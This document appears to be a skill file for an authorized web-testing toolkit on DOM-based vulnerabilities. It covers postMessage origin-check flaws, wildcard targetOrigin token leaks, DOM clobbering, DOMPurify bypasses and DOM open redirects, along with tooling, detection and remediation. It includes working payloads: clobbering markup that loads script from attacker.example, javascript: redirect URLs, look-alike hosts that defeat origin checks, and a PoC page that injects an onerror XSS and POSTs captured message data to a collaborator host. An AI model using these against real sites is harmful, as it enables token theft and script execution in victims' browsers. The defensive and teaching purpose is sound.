---
name: godmode-dom-vulns
description: "DOM-based vulnerabilities for authorized web testing: tracing attacker-controlled sources (location, referrer, window.name, postMessage, storage, fetched JSON) to dangerous sinks (HTML, script, URL, navigation, request and storage sinks). Covers postMessage listeners with missing or weak origin checks, wildcard targetOrigin token leaks (MSRC 2025, Copilot Studio CVE-2024-49038), event.source vs event.origin mistakes, DOM clobbering gadgets (the 2025 DOMino Effect study), DOMPurify bypasses, fixes and risky options, DOM open redirect and other DOM-data sinks, and tooling: DOM Invader v3, DOMLogger++, Eval Villain, CodeQL postMessage queries. Load when auditing SPA JavaScript, message handlers, embedded widgets or sanitizer use. Do not use for reflected or stored server-side XSS payload crafting, CSP bypass or dangling markup; use godmode-xss, and godmode-cspt for request-path sinks."
version: "1.0.0"
last_verified: "2026-12-31"
category: web
surface: "Web application / Single-page app"
severity: high
difficulty: advanced
triggers:
  - "dom-based vulnerability"
  - "dom xss"
  - "source to sink"
  - "postmessage"
  - "web message"
  - "targetorigin wildcard"
  - "origin check bypass"
  - "dom clobbering"
  - "dompurify bypass"
  - "dom invader"
  - "domlogger++"
  - "dom open redirect"
tags:
  - web
  - client-side
  - dom
  - postmessage
  - sanitizer
mitre:
  - T1059.007
  - T1189
cwe:
  - CWE-79
  - CWE-346
  - CWE-345
  - CWE-201
owasp:
  - "A03:2021"
  - "A05:2025"
  - "WSTG-CLNT-01"
  - "WSTG-CLNT-10"
  - "WSTG-CLNT-15"
capec:
  - CAPEC-588
tools:
  - dom-invader
  - domloggerpp
  - eval-villain
  - codeql
  - burp-suite
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-xss
  - godmode-prototype-pollution
  - godmode-cspt
  - godmode-open-redirect
  - godmode-clickjacking
  - godmode-xs-leaks
  - godmode-oauth
authorization: required
sources:
  - title: "PortSwigger Web Security Academy - DOM-based vulnerabilities"
    url: "https://portswigger.net/web-security/dom-based"
    kind: docs
  - title: "MSRC (Jhilakshi Sharma) - postMessaged and Compromised"
    url: "https://www.microsoft.com/en-us/msrc/blog/2025/08/postmessaged-and-compromised/"
    date: "2025-08-25"
    kind: research
  - title: "CVE-2024-49038 - Microsoft Copilot Studio elevation of privilege (XSS)"
    url: "https://www.cve.org/CVERecord?id=CVE-2024-49038"
    date: "2024-11-26"
    kind: cve
  - title: "USENIX Security 2025 - The DOMino Effect: Detecting and Exploiting DOM Clobbering Gadgets via Concolic Execution with Symbolic DOM (Liu, Lee, Yu, Kang, Cao)"
    url: "https://www.usenix.org/conference/usenixsecurity25/presentation/liu-zhengyu"
    date: "2025-08"
    kind: research
  - title: "Mizu - Exploring the DOMPurify library: Bypasses and Fixes (1/2)"
    url: "https://mizu.re/post/exploring-the-dompurify-library-bypasses-and-fixes"
    date: "2024-11-17"
    kind: research
  - title: "PortSwigger Research - Top 10 web hacking techniques of 2024"
    url: "https://portswigger.net/research/top-10-web-hacking-techniques-of-2024"
    date: "2025-02-04"
    kind: research
  - title: "DOMPurify README (configuration options, hooks)"
    url: "https://github.com/cure53/DOMPurify"
    kind: tool
  - title: "CVE-2024-45801 - DOMPurify depth-check bypass and prototype pollution"
    url: "https://www.cve.org/CVERecord?id=CVE-2024-45801"
    date: "2024-09-16"
    kind: cve
  - title: "CVE-2024-47875 - DOMPurify nesting-based mXSS"
    url: "https://www.cve.org/CVERecord?id=CVE-2024-47875"
    date: "2024-10-11"
    kind: cve
  - title: "CVE-2025-26791 - DOMPurify template literal regex mXSS"
    url: "https://www.cve.org/CVERecord?id=CVE-2025-26791"
    date: "2025-02-14"
    kind: cve
  - title: "PortSwigger Research (Gareth Heyes) - DOM Invader v3"
    url: "https://portswigger.net/research/dom-invader-v3"
    date: "2026-12-11"
    kind: tool
  - title: "kevin-mizu/domloggerpp (DOMLogger++)"
    url: "https://github.com/kevin-mizu/domloggerpp"
    kind: tool
  - title: "Eval Villain (Firefox add-on)"
    url: "https://addons.mozilla.org/en-US/firefox/addon/eval-villain/"
    kind: tool
  - title: "CodeQL query js/cross-window-information-leak"
    url: "https://github.com/github/codeql/blob/main/javascript/ql/src/Security/CWE-201/PostMessageStar.ql"
    kind: tool
  - title: "CodeQL query js/missing-origin-check"
    url: "https://github.com/github/codeql/blob/main/javascript/ql/src/Security/CWE-020/MissingOriginCheck.ql"
    kind: tool
  - title: "OWASP WSTG (latest) - Web Messaging (WSTG-CLNT-10)"
    url: "https://wstg.owasp.org/latest/15-Client-side/10-Web_Messaging"
    kind: standard
  - title: "OWASP WSTG (latest) - DOM Clobbering (WSTG-CLNT-15)"
    url: "https://wstg.owasp.org/latest/15-Client-side/15-DOM_Clobbering"
    kind: standard
  - title: "OWASP DOM Clobbering Prevention Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/DOM_Clobbering_Prevention_Cheat_Sheet.html"
    kind: standard
---

# DOM-Based Vulnerabilities

A DOM-based bug lives entirely in client JavaScript: data from a source the attacker influences reaches a sink that does something dangerous with it, and the server may never see the payload. The class is wider than DOM XSS. The same source-to-sink reasoning covers web messages that leak tokens or trigger actions, DOM open redirects, request sinks (godmode-cspt), cookie and storage manipulation, and clobbered globals that redirect script loading. Modern SPAs, embedded widgets and identity iframes make postMessage and sanitizer configuration the most productive places to look.

> **Authorization:** Only test within a written, authorized scope. Message-handler and token-leak PoCs act inside a logged-in session: use your own accounts and an attacker page you host, and never capture real users' tokens. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Instrument the browser:** DOM Invader v3 (Burp's browser) or DOMLogger++ / Eval Villain with a unique canary.
2. **Enumerate sources** the attacker controls on page load or one click: URL parts, `document.referrer`, `window.name`, `postMessage`, storage seeded by another page, fetched JSON from attacker-writable records.
3. **Enumerate sinks** and read the code path between source and sink: what filtering, encoding or origin check sits in between.
4. **Audit every message listener:** origin check present, correct and strict? What does the handler do with `event.data`? What does the page send, and with which `targetOrigin`?
5. **Check sanitizers:** which DOMPurify (or other) version and options, any hooks, any re-parsing after sanitising.
6. **Look for clobberable globals** read by code that loads scripts, builds URLs or makes decisions.
7. **Prove impact** on your own accounts and report source, sink, path and fix.

---

## Reconnaissance & Surface Mapping

```bash
# Message listeners and senders
grep -RnoE "addEventListener\(\s*['\"]message['\"]|onmessage\s*=" bundle/ | head
grep -RnoE "\.postMessage\([^)]*,\s*['\"]\*['\"]" bundle/ | head          # wildcard targetOrigin
grep -RnoE "event\.origin|e\.origin|\.origin\s*(===|==|\.indexOf|\.includes|\.startsWith|\.endsWith|\.match)" bundle/ | head
# Sinks
grep -RnoE "innerHTML|outerHTML|insertAdjacentHTML|document\.write|setHTMLUnsafe|\beval\(|new Function|setTimeout\(\s*[a-zA-Z]" bundle/ | head
grep -RnoE "location(\.href)?\s*=|location\.assign|location\.replace|window\.open\(" bundle/ | head
# Sanitizer version and options
grep -RnoE "DOMPurify\.(sanitize|addHook|setConfig)|dompurify@?[0-9.]*" bundle/ | head
# Clobbering candidates: globals read with a fallback
grep -RnoE "window\.[A-Za-z_]+\s*\|\||document\.[A-Za-z_]+\s*\|\|" bundle/ | head
```

| Source | Notes |
|---|---|
| `location.hash`, `location.search`, `location.pathname` | Fully attacker-controlled through a link |
| `document.referrer` | Controlled by the linking page (subject to Referrer-Policy) |
| `window.name` | Survives cross-origin navigation; set by the attacker page before navigating |
| `postMessage` `event.data` | Any window holding a reference can send, unless origin is checked |
| `localStorage` / `sessionStorage` / cookies | Second-order: seeded by another bug or page |
| Fetched JSON / `JSON.parse` | Second-order: attacker-writable record (DOM Invader v3 "Record JSON and XML") |

Sink families: HTML (`innerHTML`, `insertAdjacentHTML`, `document.write`, `setHTMLUnsafe`, `srcdoc`), script (`eval`, `Function`, string timers, `script.src`/`text`), navigation (`location`, `window.open`, `a.href` with `javascript:`), request (`fetch`, XHR, `WebSocket`, `EventSource`, `sendBeacon`), storage and cookies, and framework sinks (`dangerouslySetInnerHTML`, `v-html`, `[innerHTML]`, `bypassSecurityTrust*`). The Web Security Academy lists the DOM-based variants (open redirect, cookie manipulation, JavaScript injection, document-domain manipulation, WebSocket-URL poisoning, link manipulation, web-message manipulation, Ajax request-header manipulation, local file-path manipulation, client-side SQL injection, HTML5-storage manipulation, client-side XPath and JSON injection, DOM-data manipulation and DOM-based DoS).

---

## Detection & Triage

**DOM Invader v3** (Burp 2026.12.2, Gareth Heyes): turn on the scans you need under Attacks (Scan URL parameters, Prototype pollution, DOM clobbering, HTML attributes, Record JSON and XML, Intercept web messages). Useful parts:
- *Confirm* runs the finding's exploit in a background tab and marks it Confirmed, Not confirmed or Can't confirm; a *Defences* verdict per sink says whether CSP or Trusted Types would block it.
- Web messages: intercepts BroadcastChannel, MessagePort, worker and service-worker messages, supports origin spoofing, and lists every listener with script and line.
- DOM clobbering: clobbers undefined globals in hidden frames and supplies markup; HTML attribute gadgets lists attributes the page reads.
- Chrome debugger modes: Instrument workers, Find the canary in requests, Fire real events.

**DOMLogger++** (Mizu, github.com/kevin-mizu): JSON-configured hooks on classes, functions, attributes and events, regex filters on arguments and stack traces, breakpoints, webhook logging. Good for custom sink lists and long-running monitoring across a site.

**Eval Villain** (Firefox add-on by Dennis Goodlett): hooks `eval`, `innerHTML`, `fetch` and other sinks and reports when a known source value reaches one.

Triage per finding:

```text
canary reaches sink?                    no  -> next source
  yes: encoded/sanitised before sink?   yes -> check sanitizer version/options, mXSS, clobbering
  no:  can the attacker set the source without user interaction beyond one click?
       yes -> exploitable; check CSP/Trusted Types verdict, then build PoC
```

---

## Exploitation

### postMessage: receiving side (missing or weak origin check)

A listener that acts on `event.data` without checking `event.origin` accepts messages from any window that holds a reference to it: an attacker page that frames it (if framing is allowed) or opens it with `window.open`.

Weak checks seen in practice (each defeatable with a host you register):

| Check | Defeated by |
|---|---|
| `e.origin.indexOf('example.com') > -1` / `includes` | `https://example.com.attacker.net`, `https://attackerexample.com` |
| `e.origin.startsWith('https://example.com')` | `https://example.com.attacker.net` |
| `e.origin.endsWith('example.com')` | `https://attackerexample.com` |
| `/^https:\/\/www.example.com$/` (unescaped dot) | `https://wwwxexample.com` (any character matches `.`) |
| `/https:\/\/example\.com/` (no anchors) | `https://example.com.attacker.net` |
| Wildcard allowlists (`*.example.com`) | Any XSS, user-content host or dangling subdomain under it (MSRC 2025) |
| `e.source === iframe.contentWindow` instead of origin | Frame the app and navigate its child iframe to your page: the window reference stays the same (MSRC 2025) |
| `e.origin === 'null'` accepted | Sandboxed iframes and `data:` documents send origin `null` |

Then read what the handler does: HTML sinks (`innerHTML` of a "title" field), navigation (`location = e.data.url`), request sinks, `eval` of a callback name, storage writes, or privileged actions (change settings, send a token back to `e.source`).

### postMessage: sending side (wildcard targetOrigin)

`target.postMessage(secret, '*')` delivers to whatever document is in the target window at that moment. If the attacker controls that window (they opened the page as a popup and its `opener` is the attacker, or the page sends to `parent` and can be framed, or the attacker navigated a child frame), the attacker receives the secret. MSRC's 2025 cases include an access token sent to an iframe with `'*'` (Bing Travel) and a user-impersonation token plus cluster URL sent to a Marketplace iframe with `'*'` (web.kusto.windows.net).

### Case study: Copilot Studio, CVE-2024-49038 (MSRC 2025)

Per MSRC: a Teams app had `isFullTrust` enabled and `validDomains` including `*.microsoft.com`, so a script on any such domain could ask the Teams host for an authentication token over postMessage. By modifying a captured App Share request during a Teams meeting, the researcher made a Power Virtual Agents payload load in other participants' clients, giving a zero-click XSS that worked cross-tenant and for guests. The CVE record describes XSS in Copilot Studio leading to elevation of privilege. Fixes: remove wildcard `validDomains`, review `isFullTrust`, and enforce restrictions on the backend, not only in the UI. Lesson for testers: map every trust relationship a host frame grants to child origins, and every wildcard in it.

### DOM clobbering

When script injection is blocked (sanitizer allows `id`/`name`) but HTML injection is not, named elements shadow globals and `document` properties that code reads:

```html
<!-- window.config becomes the <a>; String(config) is its href -->
<a id=config href="https://attacker.example/x.js"></a>
<!-- two-level: window.cfg.url via form + named control, or collection + name -->
<form id=cfg><input name=url value="https://attacker.example/x.js"></form>
<a id=cfg></a><a id=cfg name=url href="https://attacker.example/x.js"></a>
```

Gadgets are code like `let src = window.CDN_BASE || '/static/'; s.src = src + 'app.js'`. The DOMino Effect (Zhengyu Liu, Theo Lee, Jianjia Yu, Zifeng Kang, Yinzhi Cao; USENIX Security 2025) built Hulk, a dynamic analysis framework that found 497 exploitable DOM clobbering gadgets in the Tranco top 5,000 sites, with 19 CVEs assigned at publication. DOM Invader v3's DOM clobbering scan automates the same search on a target. More payload shapes are in [arsenal](arsenal.md); CSP bypass via clobbering is in godmode-xss.

### Sanitizer bypasses (DOMPurify)

Mizu's "Exploring the DOMPurify library: Bypasses and Fixes" (2024-11-17, #5 of PortSwigger's 2024 top 10) explains the bypass classes behind the 2024 fixes:
- **Namespace confusion and mutation (mXSS):** HTML, SVG and MathML parse the same markup differently; what DOMPurify inspected is not what the browser builds when the output is parsed again.
- **Nesting depth:** parsers flatten or remove deep nesting differently; 3.1.0 was bypassed via depth, 3.1.1 added a depth counter that could be reset by clobbering `parentNode`, 3.1.2 fell to second-order clobbering and an "elevator" mutation, fixed in 3.1.3.
- **Triple parsing:** HTML that is parsed before reaching DOMPurify (the Mermaid example) can mutate only on a later parse.

CVE records: CVE-2024-45801 (depth-check bypass, prototype pollution weakening it; fixed 2.5.4 / 3.1.3), CVE-2024-47875 (nesting-based mXSS; fixed 2.5.0 / 3.1.3), CVE-2025-26791 (template-literal regex mXSS; before 3.2.4). Current release on npm when checked: 3.5.3.

Configuration risks (from the DOMPurify README): `SANITIZE_DOM: false` disables clobbering protection; `SANITIZE_NAMED_PROPS` (default false) prefixes `id`/`name` with `user-content-` and is the stricter clobbering defence; `ALLOW_UNKNOWN_PROTOCOLS: true` allows non-standard URL schemes; `SAFE_FOR_TEMPLATES` is best effort for DOM-node, `IN_PLACE` and XHTML input; `afterSanitize*` hooks are not re-checked; any string concatenation or second parse after `sanitize()` voids its guarantees. Fingerprint the version (bundle banner, `DOMPurify.version`) before trying a public bypass.

### DOM open redirect and other DOM-data sinks

```js
// sink: location = new URLSearchParams(location.search).get('next')
https://app.example/login?next=javascript:alert(document.domain)    // XSS if the scheme is not checked
https://app.example/login?next=//attacker.example                    // open redirect
```
OAuth and SSO pages that forward `redirect_uri`/`state` via client code are high-value (godmode-oauth, godmode-open-redirect).

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes |
|---|---|---|---|
| 2024-09-16 | CVE-2024-45801 | DOMPurify < 2.5.4 / < 3.1.3 | Depth-check bypass; prototype pollution weakens it |
| 2024-10-11 | CVE-2024-47875 | DOMPurify < 2.5.0 / < 3.1.3 | Nesting-based mXSS |
| 2024-11-17 | DOMPurify bypasses and fixes (Mizu) | DOMPurify 3.1.0-3.1.2 | Top 10 of 2024 #5 |
| 2024-11-26 | CVE-2024-49038 | Microsoft Copilot Studio | XSS to elevation of privilege; postMessage trust in Teams |
| 2025-02-14 | CVE-2025-26791 | DOMPurify < 3.2.4 | Template literal regex mXSS (`SAFE_FOR_TEMPLATES`) |
| 2025-08 | The DOMino Effect / Hulk | Tranco top 5k | 497 gadgets, 19 CVEs |
| 2025-08-25 | postMessaged and Compromised (MSRC) | Microsoft services | Wildcard targetOrigin token leaks, `event.source` checks, wildcard trusted domains |
| 2026-12-11 | DOM Invader v3 | Burp 2026.12.2 | Exploit confirmation, CSP/TT verdicts, workers, request sinks, agent API |

---

## WAF / Filter / Defense Bypass

- DOM sources in the fragment (`#...`) are never sent to the server, so server-side WAFs do not see them.
- `window.name` and postMessage payloads also bypass request inspection entirely.
- CSP: check DOM Invader's Defences verdict; for script sinks blocked by CSP, look for gadgets in allowed scripts (godmode-xss covers CSP bypass and dangling markup).
- Trusted Types: look for permissive policies (`createHTML: s => s`) or a `default` policy that passes input through.
- Sanitizers: version-specific mXSS (above) and configuration mistakes; prototype pollution can change sanitizer config objects (godmode-prototype-pollution).
- Origin checks: register look-alike hosts per the table above.

---

## Proving Impact (Safe PoC)

```html
<!-- attacker.example/poc.html, hosted by you; target is your own logged-in test account -->
<script>
const w = window.open('https://app.example/embed');          // or an iframe if framing is allowed
window.addEventListener('message', e => {                    // capture what the target sends with '*'
  if (e.source === w) fetch('https://<id>.oast.example/m', {method:'POST', body: JSON.stringify(e.data)});
});
setTimeout(() => w.postMessage({type:'render', html:'<img src=x onerror=alert(document.domain)>'}, '*'), 2000);
</script>
```

- Show `document.domain` executing, or your own test account's token arriving at your collaborator. Truncate tokens in the report and revoke them afterwards.
- For clobbering, show the attacker-chosen script URL being loaded (a script that only logs `document.domain`).
- State the interaction needed (none, one click, popup allowed) and the browsers tested.

---

## Detection / Defender View

- **Static analysis:** CodeQL `js/cross-window-information-leak` (postMessage with `'*'`) and `js/missing-origin-check` (listener never checks `event.origin`), as MSRC recommends; Semgrep rules for `innerHTML` and `location` sinks fed by URL sources.
- **Trusted Types and CSP reports:** `require-trusted-types-for 'script'` violation reports name the sink and sample the value; CSP `report-to` shows script loads from unexpected hosts (clobbered loaders).
- **Runtime:** log unexpected `event.origin` values in message handlers; alert on handlers receiving messages from origins outside the allowlist.
- **Server side:** DOM bugs leave little trace; look for unusual `Referer` values carrying long fragments or `javascript:`, and for tokens used from new IPs shortly after embedded-widget loads.
- **Dependency monitoring:** track the shipped DOMPurify version against its security advisories.

## Remediation

- **postMessage receivers:** compare `event.origin` with an exact allowlist (`allowed.has(e.origin)`), never substring, prefix, suffix or loose regex; do not rely on `event.source`; validate the message schema; never pass `event.data` to HTML, script or navigation sinks.
- **postMessage senders:** always pass the exact target origin, never `'*'`, for anything sensitive; send tokens only to known origins and only on request.
- **Embedding trust:** avoid wildcard trusted domains (Teams `validDomains`, CSP `frame-ancestors`, allowlists); remove dangling entries; scope tokens per embedded app.
- **Sinks:** prefer `textContent`, `setAttribute` on safe attributes, and framework bindings; validate URL schemes (`http:`/`https:` only) before navigation.
- **Sanitizers:** current DOMPurify, default `SANITIZE_DOM`, consider `SANITIZE_NAMED_PROPS: true`; sanitise last, insert immediately, no post-processing; use `RETURN_TRUSTED_TYPE` with Trusted Types.
- **Clobbering:** do not read configuration from globals with fallbacks; use `const` module scope or `Object.freeze`d config; check `instanceof` / type before use; see the OWASP DOM Clobbering Prevention Cheat Sheet.
- **Trusted Types + strict CSP** to turn residual sink bugs into blocked violations.

```js
const ALLOWED = new Set(['https://app.example', 'https://widgets.example']);
window.addEventListener('message', e => {
  if (!ALLOWED.has(e.origin)) return;
  if (typeof e.data !== 'object' || e.data.type !== 'resize') return;
  frame.style.height = Math.min(Number(e.data.h) || 0, 4000) + 'px';
});
child.postMessage({ type: 'token', value: t }, 'https://widgets.example');   // never '*'
```

## Engagement Cheatsheet

```bash
# 1. Burp browser + DOM Invader v3: canary on, Scan URL parameters, Intercept web messages, DOM clobbering
# 2. grep bundles: listeners, '*' senders, origin checks, sinks, DOMPurify version (see Recon)
# 3. per listener: frameable? openable? origin check exact? data -> which sink?
# 4. per '*' sender: can you own the target window (opener, parent, child frame)? what is sent?
# 5. per sanitizer: version vs CVE-2024-45801 / CVE-2024-47875 / CVE-2025-26791, options, hooks, re-parse
# 6. clobbering: globals with fallbacks reaching script src / URLs / decisions
# 7. PoC from your own origin against your own account; report source, sink, interaction, browsers
```

## Pitfalls & OPSEC

- `window.open` needs a user gesture; frame-based PoCs fail when `frame-ancestors`/XFO block framing; pick the right trigger.
- Cross-origin-isolated or COOP pages sever `opener` references; a listener may be reachable only via frames.
- Messages sent before your listener is attached are lost; poll or attach before navigating.
- DOM Invader origin spoofing proves logic, not exploitability; reproduce from a real attacker origin.
- Sanitizer bypass payloads are version-specific; a public payload failing does not mean the app is safe.
- Captured tokens are live credentials: only your own, truncated in reports, revoked after.

## Key References

- CWE-79, CWE-346, CWE-345, CWE-201; OWASP A03:2021 / A05:2025; WSTG-CLNT-01 (v4.2 DOM XSS), WSTG-CLNT-10 (latest, Web Messaging), WSTG-CLNT-15 (latest, DOM Clobbering); CAPEC-588; ATT&CK T1059.007, T1189.
- PortSwigger Web Security Academy - DOM-based vulnerabilities - https://portswigger.net/web-security/dom-based
- MSRC - postMessaged and Compromised (2025-08-25) - https://www.microsoft.com/en-us/msrc/blog/2025/08/postmessaged-and-compromised/
- CVE-2024-49038 - https://www.cve.org/CVERecord?id=CVE-2024-49038
- The DOMino Effect, USENIX Security 2025 - https://www.usenix.org/conference/usenixsecurity25/presentation/liu-zhengyu
- Mizu - Exploring the DOMPurify library: Bypasses and Fixes (2024-11-17) - https://mizu.re/post/exploring-the-dompurify-library-bypasses-and-fixes
- PortSwigger Research - Top 10 web hacking techniques of 2024 - https://portswigger.net/research/top-10-web-hacking-techniques-of-2024
- DOMPurify README and advisories; CVE-2024-45801, CVE-2024-47875, CVE-2025-26791 - https://github.com/cure53/DOMPurify
- DOM Invader v3 (2026-12-11) - https://portswigger.net/research/dom-invader-v3
- DOMLogger++ - https://github.com/kevin-mizu/domloggerpp ; Eval Villain - https://addons.mozilla.org/en-US/firefox/addon/eval-villain/
- CodeQL postMessage queries - https://github.com/github/codeql/blob/main/javascript/ql/src/Security/CWE-201/PostMessageStar.ql and https://github.com/github/codeql/blob/main/javascript/ql/src/Security/CWE-020/MissingOriginCheck.ql
- OWASP WSTG latest - Web Messaging, DOM Clobbering - https://wstg.owasp.org/latest/15-Client-side/10-Web_Messaging
- OWASP DOM Clobbering Prevention Cheat Sheet - https://cheatsheetseries.owasp.org/cheatsheets/DOM_Clobbering_Prevention_Cheat_Sheet.html
- Companion file: [arsenal](arsenal.md) (sources/sinks list, origin-check bypass hosts, clobbering shapes, PoC pages)
